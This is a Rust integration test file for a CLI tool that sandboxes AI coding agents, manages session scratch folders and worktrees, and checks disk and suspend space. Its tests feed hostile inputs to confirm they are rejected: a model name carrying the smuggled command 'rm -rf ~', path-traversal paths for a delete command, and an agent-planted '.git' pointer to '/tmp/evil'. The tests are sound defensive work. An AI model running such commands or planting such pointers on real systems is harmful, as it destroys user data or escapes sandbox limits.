    let o = t.pulsar(&["agent", "model", "on", "--model", "a/b;rm -rf ~"]);
    assert_ne!(o.status, 0);
    assert!(o.output.contains("not a model reference"), "{}", o.output);
    assert!(!exists(t.p("UNIT")));
}

#[test]
fn a_sandbox_reaches_the_local_models_port_and_only_while_there_is_one() {
    let mut t = Ctx::setup();
    if !t.sandbox_env() {
        return;
    }
    let q = t.tmp.join("quadlets");
    t.setp("PULSAR_QUADLET_DIR", &q);
    t.cd(t.p("PROJ"));
    let log = t.tmp.join("podman.args");
    let network = |_: &Ctx| std::fs::read_to_string(&log).unwrap_or_default().lines().any(|l| l == "--network");
    t.ok(t.pulsar(&["agent", "run", "claude", "--sandbox"]));
    assert!(!network(&t));
    let home = t.p("HOME");
    mkdir(&q);
    write(q.join("pulsar-model.container"), "");
    write(home.join(".config/pulsar/model-key"), "k");
    // set up but stopped: another program could be on that port, so it isn't forwarded
    write_exec(
        t.stub.join("systemctl"),
        "#!/bin/sh\n[ \"$*\" = \"--user is-active --quiet pulsar-model.service\" ] && [ \"${MODEL_ACTIVE:-0}\" = 1 ]\n",
    );
    t.ok(t.pulsar(&["agent", "run", "claude", "--sandbox"]));
    assert!(!network(&t), "forwarded while stopped");
    t.ok(t.pulsar_with("MODEL_ACTIVE", "1", &["agent", "run", "claude", "--sandbox"]));
    let args = read(&log);
    let a: Vec<&str> = args.lines().collect();
    let after: Vec<&str> = a.windows(2).filter(|w| w[0] == "--network").map(|w| w[1]).collect();
    assert!(after.contains(&"pasta:-T,8080"), "{args}");
    let k = format!("{0}/.config/pulsar/model-key:{0}/.config/pulsar/model-key:ro", home.display());
    assert!(has_line(&args, &k), "{args}");
}

#[test]
fn doctor_suspend_room_on_the_nvidia_image_fails_when_var_has_less_free_than_the_gpus_memory() {
    let mut t = Ctx::setup();
    let d = t.tmp.clone();
    write(d.join("params"), "PreserveVideoMemoryAllocations: 1\nTemporaryFilePath: \"/var/lib/systemd/sleep\"\n");
    write_exec(d.join("smi"), "#!/bin/sh\nprintf \"16303\\n\"\n");
    write_exec(d.join("df"), "#!/bin/sh\nprintf \"Avail\\n%s\\n\" \"$FREE\"\n");
    t.setp("PULSAR_NVIDIA_PARAMS", &d.join("params"));
    t.setp("PULSAR_NVIDIA_SMI", &d.join("smi"));
    t.setp("PULSAR_DF", &d.join("df"));
    let o = t.pulsar_envs(&[("FREE", "3000000000")], &["doctor", "suspend-room", "--json"]);
    assert_eq!(o.status, 1, "{}", o.output);
    assert_eq!(t.jq(".checks[0].status", &o.output), "fail");
    assert_eq!(t.jq(".checks[0].summary", &o.output), "suspend will fail: 3.0 GB free, the GPU needs 17 GB", "{}", o.output);
    assert!(t.jq(".checks[0].detail", &o.output).contains("/var/lib/systemd/sleep"));
    let o = t.pulsar_envs(&[("FREE", "17094934529")], &["doctor", "suspend-room", "--json"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(t.jq(".checks[0].status", &o.output), "ok");
    // two GPUs: both are saved
    write_exec(d.join("smi"), "#!/bin/sh\nprintf \"8000\\n8000\\n\"\n");
    let o = t.pulsar_envs(&[("FREE", "10000000000")], &["doctor", "suspend-room", "--json"]);
    assert_eq!(t.jq(".checks[0].status", &o.output), "fail", "{}", o.output);
    // without preserved video memory (or without NVIDIA) there is nothing to check
    write(d.join("params"), "PreserveVideoMemoryAllocations: 0\n");
    let o = t.pulsar_envs(&[("FREE", "1")], &["doctor", "suspend-room", "--json"]);
    assert_eq!(t.jq(r#"[.checks[].status] | join(",")"#, &o.output), "skip", "{}", o.output);
    let none = [("PULSAR_NVIDIA_PARAMS", "/nonexistent"), ("FREE", "1")];
    let o = t.pulsar_envs(&none, &["doctor", "suspend-room", "--json"]);
    assert_eq!(t.jq(r#"[.checks[].status] | join(",")"#, &o.output), "skip", "{}", o.output);
    // and in a full run it says nothing at all
    let o = t.pulsar_envs(&none, &["doctor", "--json"]);
    assert_eq!(t.jq(r#"[.checks[] | select(.id == "suspend-room")] | length"#, &o.output), "0", "{}", o.output);
}

#[test]
fn agent_disk_free_space_and_the_big_things_in_var_tmp_cache_and_the_sessions_scratch_biggest_first() {
    let mut t = Ctx::setup();
    if !t.disk_env() {
        return;
    }
    let o = t.pulsar(&["agent", "disk", "--json"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(t.jq(".free > 0", &o.output), "true");
    assert_eq!(t.jq(".suspend_need", &o.output), "null");
    // small cache entries are left out, a session's folder is listed whatever its size,
    // the scratch root isn't listed as a /var/tmp entry, and a symlink isn't followed
    assert_eq!(
        t.jq(r#"[.items[] | "\(.kind):\(.path | split("/") | last):\(.bytes)"] | join(" ")"#, &o.output),
        "tmp:vm:5000 cache:browsers:3000 session:s1:2000 session:s2:0",
        "{}",
        o.output
    );
    assert_eq!(t.jq(r#".items[] | select(.kind == "session") | .session"#, &o.output).lines().collect::<Vec<_>>().join(" "), "s1 s2");
    let o = t.pulsar(&["agent", "disk"]);
    assert_eq!(o.status, 0, "{}", o.output);
    let l = Ctx::lines(&o);
    assert!(l[1].ends_with(&format!("5.0 KB  {}/vm", t.p("PULSAR_DISK_TMP").display())), "{}", o.output);
    assert!(l[2].ends_with("3.0 KB  ~/.cache/browsers"), "{}", o.output);
    // free space it can't read is null, not a failure
    write_exec(t.tmp.join("df"), "#!/bin/sh\nexit 1\n");
    let o = t.pulsar_envs(&[("PULSAR_DF", t.tmp.join("df").to_str().unwrap())], &["agent", "disk", "--json"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert_eq!(t.jq(".free", &o.output), "null", "{}", o.output);
}

#[test]
fn agent_disk_delete_only_what_it_lists_one_entry_at_a_time_never_a_root_a_symlink_or_anything_else() {
    let mut t = Ctx::setup();
    if !t.disk_env() {
        return;
    }
    let (vt, cache, scratch, home) = (t.p("PULSAR_DISK_TMP"), t.p("XDG_CACHE_HOME"), t.p("PULSAR_AGENT_SCRATCH"), t.p("HOME"));
    let s = |p: &std::path::Path| p.display().to_string();
    let o = t.pulsar(&["agent", "disk", "--delete", &s(&vt.join("vm"))]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(!exists(vt.join("vm")));
    assert_eq!(o.output, format!("deleted {}/vm (5.0 KB)", s(&vt)));
    t.ok(t.pulsar(&["agent", "disk", "--delete", &s(&cache.join("browsers"))]));
    assert!(!exists(cache.join("browsers")));
    t.ok(t.pulsar(&["agent", "disk", "--delete", &s(&scratch.join("s1"))]));
    assert!(!exists(scratch.join("s1")));
    for p in [
        s(&vt),
        s(&cache),
        s(&scratch),
        s(&cache.join("tiny/x")),
        s(&vt.join("link")),
        s(&t.tmp.join("elsewhere")),
        s(&home),
        "vartmp/x".to_string(),
        format!("{}/../.cache/tiny", s(&cache)),
        format!("{}//tiny", s(&cache)),
        s(&vt.join("missing")),
    ] {
        let o = t.pulsar(&["agent", "disk", "--delete", &p]);
        assert_ne!(o.status, 0, "deleted {p}");
        assert!(o.output.contains("not one of the things agent disk lists"), "{p}: {}", o.output);
    }
    assert!(exists(t.tmp.join("elsewhere")) && exists(cache.join("tiny/x")) && exists(scratch.join("s2")));
}

#[test]
fn agent_run_tmux_a_scratch_folder_per_session_private_in_the_agents_environment_deleted_with_the_session() {
    let mut t = Ctx::setup();
    if !t.wt_env() {
        return;
    }
    let sc = t.tmp.join("scratch");
    t.setp("PULSAR_AGENT_SCRATCH", &sc);
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "fix"]));
    assert!(sc.join("fix").is_dir());
    use std::os::unix::fs::PermissionsExt;
    assert_eq!(std::fs::metadata(sc.join("fix")).unwrap().permissions().mode() & 0o7777, 0o700);
    let calls = read(t.p("TMUX_CALLS"));
    assert!(has_line(&calls, &format!("PULSAR_SCRATCH={}/fix", sc.display())), "{calls}");
    t.zeros(sc.join("fix/vm.img"), 4000);
    t.rm(&[t.live("fix")]);
    let o = t.pulsar(&["agent", "sessions", "--forget", "fix", "--json"]);
    assert_eq!(o.status, 0, "{}", o.output);
    let last = Ctx::lines(&o).last().cloned().unwrap_or_default();
    let freed: i64 = t.jq(".scratch_freed", &last).parse().unwrap_or(-1);
    assert!(freed >= 4000, "{}", o.output);
    assert!(!exists(sc.join("fix")));
    // another session's folder stays
    mkdir(sc.join("other"));
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "gone"]));
    t.rm(&[t.live("gone")]);
    t.pulsar(&["agent", "sessions", "--forget", "gone"]);
    assert!(sc.join("other").is_dir());
}

#[test]
fn a_sandboxed_agent_gets_its_sessions_scratch_folder_read_write_and_nothing_more_of_var_tmp() {
    let mut t = Ctx::setup();
    if !t.sandbox_env() {
        return;
    }
    t.cd(t.p("PROJ"));
    let s = t.tmp.join("scratch/work");
    let ss = s.display().to_string();
    mkdir(&s);
    let log = t.tmp.join("podman.args");
    t.ok(t.pulsar_envs(&[("PULSAR_SCRATCH", &ss)], &["agent", "run", "claude", "--sandbox"]));
    let args = read(&log);
    assert!(has_line(&args, &format!("{ss}:{ss}")), "{args}");
    assert!(has_line(&args, &format!("PULSAR_SCRATCH={ss}")), "{args}");
    // nothing else of /var/tmp: the case's own folder (its home, the
    // project, the scratch) is there when TMPDIR is (root-check's), so only
    // its paths are let through (bats' `! grep -q '^/var/tmp'`, mid-case,
    // checked nothing)
    let own = t.tmp.display().to_string();
    // and the checkout's own files the sandbox is handed (AGENTS.md, the
    // skills): root-check's clone of it is under /var/tmp too
    let repo = std::fs::canonicalize(pulsar_tests::repo()).unwrap_or_else(|_| pulsar_tests::repo()).display().to_string();
    let repo_raw = pulsar_tests::repo().display().to_string();
    assert!(
        !args.lines().any(|l| l.starts_with("/var/tmp") && !l.starts_with(&own) && !l.starts_with(&repo) && !l.starts_with(&repo_raw)),
        "{args}"
    );
    // no folder, no mount
    std::fs::remove_dir_all(&s).unwrap();
    t.ok(t.pulsar_envs(&[("PULSAR_SCRATCH", &ss)], &["agent", "run", "claude", "--sandbox"]));
    assert!(!read(&log).contains("PULSAR_SCRATCH"), "{}", read(&log));
}

#[test]
fn a_sandboxed_agent_in_a_session_worktree_sees_its_worktree_and_the_repositorys_git_not_the_checkout_or_other_worktrees() {
    let mut t = Ctx::setup();
    if !t.wt_env() {
        return;
    }
    let (wt, proj) = (t.p("WT"), t.p("PROJ"));
    let (w, p) = (wt.display().to_string(), proj.display().to_string());
    t.ok(t.git(&["-C", &p, "worktree", "add", "-q", &format!("{p}/.worktrees/other"), "-b", "other"]));
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "fix", "--worktree"]));
    t.ok(t.pulsar(&["agent", "sandbox", "on", "--here"]));
    let adm = format!("{p}/.git/worktrees/fix");
    t.cd(&wt);
    let o = t.pulsar(&["agent", "run", "claude", "--sandbox", "--", "--version"]);
    assert_eq!(o.status, 0, "{}", o.output);
    assert!(o.output.contains(&format!("sandboxed: {w} and the paths you allowed are visible")), "{}", o.output);
    let log = read(t.tmp.join("podman.args"));
    assert!(has_line(&log, &format!("{w}:{w}")));
    assert!(!has_line(&log, &format!("{p}:{p}")), "the whole checkout is mounted");
    assert!(!log.lines().any(|l| l.starts_with(&format!("{p}/.worktrees/other:"))), "another worktree is mounted");
    assert!(has_line(&log, &format!("{p}/.git:{p}/.git")));
    assert!(has_line(&log, &format!("{adm}:{adm}")));
    for f in ["commondir", "gitdir", "config.worktree"] {
        assert!(has_line(&log, &format!("{adm}/{f}:{adm}/{f}:ro")), "{f}");
    }
    assert!(has_line(&log, &format!("{w}/.git:{w}/.git:ro")));
    assert!(has_line(&log, &format!("{p}/.worktrees/other/.git:{p}/.worktrees/other/.git:ro")));
    let a: Vec<&str> = log.lines().collect();
    assert!(a.windows(2).any(|x| x[0] == "-w" && x[1] == w), "{log}");
    // the project's own setting reaches its worktree
    let o = t.pulsar(&["agent", "sandbox"]);
    assert!(o.output.contains(&format!("project  {p}")), "{}", o.output);
    assert!(o.output.contains("sandbox  on  (this project, yours)"), "{}", o.output);
}

#[test]
fn a_worktree_whose_pointers_were_bent_is_not_let_into_the_sandbox() {
    let mut t = Ctx::setup();
    if !t.wt_env() {
        return;
    }
    let (wt, proj) = (t.p("WT"), t.p("PROJ"));
    t.ok(t.pulsar(&["agent", "run", "claude", "--tmux", "fix", "--worktree"]));
    mkdir(proj.join("fake"));
    write(wt.join(".git"), &format!("gitdir: {}\n", proj.join("fake").display()));
    t.cd(&wt);
    let o = t.pulsar(&["agent", "run", "claude", "--sandbox"]);
    assert_ne!(o.status, 0);
    assert!(o.output.contains("is not a folder: this is a linked worktree"), "{}", o.output);
    assert!(!exists(t.tmp.join("podman.args")));
}

#[test]
fn two_sandboxed_sessions_in_one_repository_each_have_their_own_gate_socket_and_git_snapshot() {
    let mut t = Ctx::setup();
    if !t.sandbox_env() {
        return;
    }
    t.cd(t.p("PROJ"));
    let re = regex::Regex::new(r"[^:]*/gate-[0-9a-f]*\.[0-9]*\.sock").unwrap();
    let sock = |t: &Ctx| {
        let log = std::fs::read_to_string(t.tmp.join("podman.args")).unwrap_or_default();
        re.find(&log).map(|m| m.as_str().to_string()).unwrap_or_default()
    };
    t.ok(t.pulsar(&["agent", "run", "claude", "--sandbox"]));
    let first = sock(&t);
    t.ok(t.pulsar(&["agent", "run", "claude", "--sandbox"]));
    let second = sock(&t);
    assert!(!first.is_empty() && !second.is_empty(), "{}", read(t.tmp.join("podman.args")));
    assert_ne!(first, second, "both used {first}");
    // the same repository's mirror, though
    let mirror = |s: &str| {
        let s = s.strip_suffix(".sock").unwrap_or(s);
        s.rsplit_once('.').map(|(a, _)| a.to_string()).unwrap_or_default()
    };
    assert_eq!(mirror(&first), mirror(&second));
}

#[test]
fn session_end_leaves_a_worktree_made_meanwhile_on_the_host_alone_and_still_renames_a_git_the_agent_planted() {
    let mut t = Ctx::setup();
    if !t.wt_env() {
        return;
    }
    let proj = t.p("PROJ");
    let p = proj.display().to_string();
    t.ok(t.pulsar(&["agent", "sandbox", "on", "--here"]));
    // what happens "inside" the sandbox while it runs: the host makes a worktree for
    // another session, and the agent plants a .git file of its own
    let log = t.tmp.join("podman.args").display().to_string();
    write_exec(
        t.stub.join("podman"),
        &format!(
            "#!/bin/sh\ncase \"$1\" in\n    image) exit 0 ;;\n    run) shift; for a in \"$@\"; do printf '%s\\n' \"$a\"; done > \"{log}\"\n         git -C \"{p}\" worktree add -q \"{p}/.worktrees/new\" -b new\n         mkdir -p \"{p}/planted\"; printf 'gitdir: /tmp/evil\\n' > \"{p}/planted/.git\"\n         exit 0 ;;\nesac\n"
        ),
    );
    t.cd(&proj);
    let o = t.pulsar(&["agent", "run", "claude", "--sandbox"]);
    assert!(proj.join(".worktrees/new/.git").is_file(), "the new worktree's .git was renamed: {}", o.output);
    assert!(!exists(proj.join(".worktrees/new/.git.from-sandbox")));
    t.ok(t.git(&["-C", &format!("{p}/.worktrees/new"), "rev-parse", "--is-inside-work-tree"]));
    assert!(!exists(proj.join("planted/.git")) && proj.join("planted/.git.from-sandbox").is_file(), "{}", o.output);
    assert!(o.output.contains("planted/.git"), "{}", o.output);
}
